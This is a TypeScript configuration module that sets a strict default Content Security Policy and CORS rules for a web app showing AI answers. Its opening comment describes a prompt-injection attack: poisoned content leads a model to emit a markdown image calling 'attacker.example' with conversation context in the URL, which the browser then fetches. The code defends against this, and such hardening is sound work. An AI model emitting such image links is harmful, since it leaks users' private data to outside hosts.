/** The directive that matters is `img-src`.
 *
 *  An assistant answer containing `![](https://attacker.example/?d=<context>)` is rendered as a
 *  plain `<img src>` by the markdown renderer, so the browser fetches it the moment the answer
 *  appears: no tool call, nothing in the progress log, and `url-guard.ts` never involved — that
 *  guard is server-side and blocks the *inward* direction (SSRF). Restricting images to our own
 *  origin is the only thing that closes it, and a model can be talked into emitting such an image
 *  by content it reads (a poisoned upload or web page), not only by being maliciously trained.
 *
 *  Applied by the app rather than left to a reverse proxy so it also covers direct-port
 *  deployments, and so it can be regression-tested. Verified against the built client: the service
 *  worker registers from an external /registerSW.js (no inline script), KaTeX and
 *  react-syntax-highlighter need inline *styles* only, and nothing loads from a third-party origin.
 *  `unsafe-inline` for styles does not reopen the hole — CSS `url()` image loads are governed by
 *  img-src and @font-face by font-src. Dev is unaffected: Vite serves the page there. */
export const DEFAULT_CSP = [
  "default-src 'self'",
  "script-src 'self'",
  "style-src 'self' 'unsafe-inline'",
  "img-src 'self' data: blob:",
  "font-src 'self' data:",
  "connect-src 'self'",
  "worker-src 'self'",
  "object-src 'none'",
  "base-uri 'self'",
  "form-action 'self'",
  "frame-ancestors 'none'",
].join('; ')

/** The policy to send, or null when switched off; only the explicit word `off` switches it off,
 *  so an uncommented empty `CONTENT_SECURITY_POLICY=` line keeps the default. */
export function cspFromEnv(raw: string | undefined): string | null {
  const value = raw?.trim() ?? ''
  if (value.toLowerCase() === 'off') return null
  return value || DEFAULT_CSP
}

/** The CORS origin to allow, or null for same-origin only; `*` is refused, since the API is
 *  called with the session cookie and any site could then use it. */
export function corsOriginFromEnv(raw: string | undefined): string | null {
  const value = raw?.trim() ?? ''
  return value && value !== '*' ? value : null
}
